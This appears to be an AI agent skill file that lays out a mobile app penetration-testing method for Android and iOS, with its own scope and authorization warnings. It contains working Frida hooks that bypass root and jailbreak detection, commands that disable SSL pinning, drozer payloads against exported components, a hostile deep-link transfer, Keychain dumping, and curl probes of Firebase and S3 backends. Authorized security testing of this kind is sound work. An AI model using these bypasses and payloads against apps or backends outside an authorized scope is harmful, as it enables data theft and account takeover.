---
name: offensive-mobile
description: 'Attacks Android and iOS applications and the backends they talk to. Covers
  static analysis (apktool + jadx for Android, class-dump / Hopper / IDA for iOS), dynamic
  instrumentation with Frida and Objection, SSL-pinning and root/jailbreak-detection bypass,
  insecure local storage (SharedPreferences, Android Keystore misuse, NSUserDefaults, iOS
  Keychain ACLs), exported-component and IPC abuse (activities/services/providers/receivers,
  PendingIntent hijack, deep-link and URL-scheme redirection), WebView flaws (JavaScriptInterface,
  file:// access), Firebase/S3/Azure backend leakage, and testing every mobile API like a web
  app through Burp. Use for a mobile app pentest, bug-bounty mobile triage, or reverse-engineering
  an APK/IPA. Activates for apktool, jadx, Frida, Objection, SSL pinning, jailbreak/root bypass,
  Keychain/Keystore, deep links, exported activity, and AndroidManifest.

  '
domain: cybersecurity
subdomain: mobile-security
tags:
- android
- ios
- frida
- objection
- apktool
- ssl-pinning-bypass
- exported-components
- keychain
- deep-links
- ATT&CK-T1557
- ATT&CK-T1552.001
- ATT&CK-T1528
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1552.001
- T1528
- T1005
related_skills:
- apktool
- hunt-firebase
- hunt-ssrf
- offensive-iot
---
# Offensive: Mobile (Android + iOS)

## When to Use

Use this skill when the scope includes a mobile app — a standalone APK/IPA, a bug-bounty mobile
target, or the client half of a product whose "real" attack surface is its backend. Mobile
testing has two distinct halves: the **client** (what secrets it stores, what it exports, what
its instrumentation reveals) and the **API** (every backend it talks to, which you test like a
web app). Most high-impact findings are on the API side, reachable once you defeat pinning.

High-value targets and where the bugs live:

- **The backend API** — auth, IDOR, and business-logic bugs behind SSL pinning. Break pinning,
  then test in Burp.
- **Exported components (Android)** — `exported="true"` activities/providers callable by any app
  → auth bypass, arbitrary content-provider reads.
- **Insecure storage** — tokens/keys in SharedPreferences/NSUserDefaults, or Keystore/Keychain
  items with weak ACLs, recoverable from a rooted/jailbroken device.
- **Deep links / URL schemes / WebViews** — attacker-reachable entry points that redirect flows
  or expose `JavaScriptInterface` to hostile pages.
- **Leaky mobile backends** — hardcoded Firebase/S3/Azure endpoints world-readable without auth
  (pivot to hunt-firebase).

**Authorization:** test only apps and backends in an explicit written scope. Instrumenting a
production app hits the vendor's live API and real user data — confirm the environment (staging
vs prod) and account ownership before you touch it.

## Prerequisites

- **Android:** a rooted device or `userdebug` AVD/Genymotion; Magisk (systemless root),
  `MagiskTrustUserCerts`, `frida-server` matching the device arch, `apktool`, `jadx`, `adb`.
- **iOS:** a jailbroken device (palera1n/checkra1n/Dopamine per iOS version), Frida, Objection,
  `frida-ios-dump`/`bagbak`, SSH-over-USB (`iproxy 2222 22`), Filza.
- **Both:** Burp Suite (or mitmproxy) with the CA trusted at system level.
- SecLists and a device on the same intercepting proxy.

## The Mobile Gate (read first — non-negotiable)

**Decompiled code and a string that looks like a secret are not a finding — a working
credential, a defeated control, or an exploited API is.** Ground every claim in demonstrated
impact.

**NOT a finding:**
- "The APK contains an API key" — many mobile keys are *meant* to be public (Firebase web keys,
  Google Maps keys with referrer restrictions). Prove it unlocks something.
- "The app has an exported activity" — exported is by-design for launchers/share targets. Show
  it bypasses auth or leaks data when called from a rogue app.
- "SSL pinning is present/absent" — that is a control state, not an exploit. The finding is what
  the intercepted traffic reveals.

**IS a finding:**
- A recovered token/key demonstrated authenticating to the backend or reading data.
- An exported component or content provider returning protected data to an unprivileged caller.
- An API bug (IDOR/auth bypass/logic flaw) found in the now-decrypted traffic.
- A deep link / WebView bridge that executes an action or leaks a token cross-origin.

**Discipline:** for every "secret" you grep out, answer "what does it unlock, and did it work?"
before reporting it.

## Workflow

### Step 1 — Static: decompile and map the surface
Android:
```bash
apktool d app.apk -o app                        # smali + resources + decoded manifest
jadx -d app_src app.apk                          # readable Java
xmllint --format app/AndroidManifest.xml | less  # exported=true, intent-filters, debuggable,
                                                 # allowBackup, custom perms, networkSecurityConfig
grep -rEn 'https?://[a-z0-9.-]+|api[_-]?key|secret|token|firebase|amazonaws|appspot' app_src/
```
iOS (jailbroken):
```bash
frida-ios-dump -o app.ipa "com.vendor.app"       # pull the decrypted IPA
unzip app.ipa && bagbak com.vendor.app           # decrypt if needed
class-dump-dyld -H Payload/App.app/App -o headers/
plutil -p Payload/App.app/Info.plist             # URL schemes, ATS exceptions, associated-domains
strings -a Payload/App.app/App | grep -Ei 'https?://|key|secret|api'
```

### Step 2 — Dynamic setup and TLS interception
Put the device on Burp, then defeat pinning so the API is visible. Prefer live Frida hooks over
repacking:
```bash
adb install app.apk && frida-ps -Uai              # confirm frida-server + target package
objection -g com.vendor.app explore
# inside objection:
android sslpinning disable
android root disable
```
iOS equivalent inside objection: `ios sslpinning disable` and `ios jailbreak disable`.
If a custom `network_security_config.xml` pins a private CA and Frida is blocked, repack:
```bash
# edit res/xml/network_security_config.xml to trust user CAs, then:
apktool b app -o app-patched.apk
apksigner sign --ks debug.keystore app-patched.apk
```

### Step 3 — Frida hooks for stubborn controls
```javascript
// Android root-detection bypass (File.exists on su/Magisk paths)
Java.perform(() => {
  const File = Java.use('java.io.File');
  File.exists.implementation = function () {
    const p = this.getAbsolutePath();
    if (p.includes('su') || p.includes('Magisk')) return false;
    return this.exists();
  };
});
```
```javascript
// iOS jailbreak-detection bypass (hide well-known paths from stat)
const stat = Module.findExportByName(null, 'stat');
Interceptor.attach(stat, { onEnter(a) {
  const p = a[0].readUtf8String();
  if (/Cydia|jailbreak|substrate|frida/i.test(p)) a[0] = Memory.allocUtf8String('/nonexistent');
}});
```
For OkHttp/`CertificatePinner`/`X509TrustManager` pinning, use the community universal bypass
(`codeshare.frida.re/@pcipolloni/universal-android-ssl-pinning-bypass-with-frida`).

### Step 4 — Insecure storage audit
```bash
# Android — pull app-private storage on a rooted device
adb shell "run-as com.vendor.app cat /data/data/com.vendor.app/shared_prefs/*.xml"
adb shell "run-as com.vendor.app ls -R /data/data/com.vendor.app/"
```
```bash
# iOS — dump the Keychain and app container
objection -g com.vendor.app explore   # then: ios keychain dump
# Filza / SSH: inspect Library/Preferences/*.plist and Documents/ for tokens
```
Flag: auth tokens/PII in cleartext prefs, Keystore/Keychain items with `kSecAttrAccessible`
set too permissively (e.g. `AfterFirstUnlock` for high-value secrets), and `allowBackup="true"`.

### Step 5 — Exported components & IPC (Android)
```bash
drozer console connect
run app.package.attacksurface com.vendor.app
run app.activity.start --component com.vendor.app .ExportedActivity --extra string url 'javascript:alert(1)'
run app.provider.query content://com.vendor.app.provider/secrets
```
Targets: `exported="true"` activities callable to skip auth; ContentProviders without proper
`grantUriPermissions` → arbitrary read; receivers doing privileged work on `BOOT_COMPLETED`;
mutable implicit `PendingIntent` handed to another app → action runs with the victim's identity.

### Step 6 — Deep links, URL schemes, WebViews
```bash
# Fire a deep link / custom scheme as a hostile app would
adb shell am start -W -a android.intent.action.VIEW -d "vendorapp://transfer?to=attacker&amt=1000"
```
Look for: deep links that trigger state changes without auth, `addJavascriptInterface` exposing
native methods to WebView content, `setAllowFileAccess(true)` / `file://` load of attacker HTML,
and iOS universal-link handlers that trust unvalidated parameters.

### Step 7 — Test the backend API like a web app
This is where severity concentrates. With pinning off and traffic in Burp, run the full web
methodology against every endpoint the app calls: authz/IDOR on `/users/<id>`, auth-token
handling, mass assignment, and SSRF on any server-side URL fetch (see hunt-ssrf). Also probe
hardcoded backends directly:
```bash
curl -s "https://<project>.firebaseio.com/.json"          # world-readable RTDB (hunt-firebase)
curl -s "https://<bucket>.s3.amazonaws.com/?list-type=2"  # public bucket listing
```

## Attack-Surface Reference

| Surface | Test | Typical finding |
|---------|------|-----------------|
| SSL pinning | Frida/Objection bypass, then Burp | API bugs behind the pin (IDOR/auth) |
| Exported activity | `am start` / drozer from a rogue app | Auth-screen bypass, unintended action |
| ContentProvider | `content query` for private URIs | Arbitrary read of app data |
| SharedPrefs / NSUserDefaults | pull + grep | Cleartext tokens, PII, session keys |
| Keystore / Keychain | `keychain dump`, check accessibility | Over-permissive ACL on high-value secret |
| Deep link / URL scheme | craft VIEW intent | Unauthenticated state change / token leak |
| WebView | inspect `addJavascriptInterface`, file access | Native bridge / local-file exfil |
| Mobile backend | direct curl to hardcoded URL | Open Firebase/S3, unauth API |

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a decompiler dump:

1. **What can the attacker do now?** A recovered secret that authenticated, an exported
   component that returned protected data to a rogue app, or an API/IDOR bug proven in
   intercepted traffic. "The APK has a key" is not enough — show it worked.
2. **What does the victim lose?** Account takeover (working token/API bug), other users' data
   (IDOR/open backend), or on-device data theft. Note the pre-condition: does the attack need a
   rooted device (low reach) or work on a stock device / from another app (high reach)?
3. **Reproducible in scope?** Same app version, correct environment (not prod-only luck), and a
   second operator can repeat from your steps with the same tools.

## Key Concepts

| Term | Definition |
|------|-----------|
| **SSL pinning** | App validates a specific server cert/key; bypassed at runtime with Frida to reveal API traffic |
| **Exported component** | Android activity/service/provider/receiver callable by other apps (`exported="true"`) |
| **PendingIntent hijack** | Mutable implicit PendingIntent an attacker fills to act with the victim app's identity |
| **Keystore / Keychain** | OS-backed secret storage; misconfigured accessibility ACLs make secrets recoverable |
| **JavaScriptInterface** | Android WebView bridge exposing native methods to page JS — RCE-adjacent if the page is hostile |
| **Frida / Objection** | Dynamic instrumentation toolkit and its runtime-security wrapper for mobile |

## Tools & Systems

- **apktool + jadx** — decode Android resources/manifest and decompile to readable Java.
- **Frida + Objection** — live hooks: SSL-pinning, root/jailbreak bypass, Keychain dump, class hooking.
- **drozer** — Android IPC/exported-component attack-surface enumeration and exploitation.
- **class-dump / Hopper / IDA / Ghidra** — iOS and native-lib reverse engineering.
- **Burp Suite / mitmproxy** — intercept the (now-unpinned) backend API for web-style testing.
- **frida-ios-dump / bagbak** — pull and decrypt IPAs from a jailbroken device.

## Common Pitfalls

- **"Hardcoded key = finding."** Firebase web keys and referrer-restricted Google keys are
  meant to be public. Prove the key unlocks data before reporting it.
- **Stopping at the client.** The high-severity bugs are almost always in the backend API —
  break pinning and actually test the endpoints, don't just enumerate the manifest.
- **Root-only attacks reported as high severity.** If an attack needs your rooted device, its
  real-world reach is limited; weight severity by whether it works on a stock device or from
  another app.
- **Fighting pinning by repacking first.** Live Frida hooks are faster and don't break app
  integrity checks; repack only when instrumentation is genuinely blocked.
- **Ignoring exported-component context.** Some exports are legitimate (share targets). The bug
  is a *protected* action or *private* data reachable without authorization.
- **Testing prod by accident.** Instrumented traffic hits real backends and real users — confirm
  the environment before you run.

## Related Skills & Chains

- **apktool** — the decode/rebuild tool skill this workflow drives for Android static analysis and repacking.
- **hunt-firebase** — the app's hardcoded Firebase/RTDB endpoint is often world-readable; confirm and enumerate it there.
- **hunt-ssrf** — any server-side URL fetch reachable through the mobile API is SSRF; reuse its OOB gate.
- **offensive-iot** — for a companion app paired to a device, this skill decompiles it and offensive-iot attacks the hardware/cloud pair.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Methodology synthesized from the OWASP
MASVS/MASTG and public mobile bug-bounty research. Source:
github.com/SnailSploit/offensive-checklist/blob/main/mobile.md*
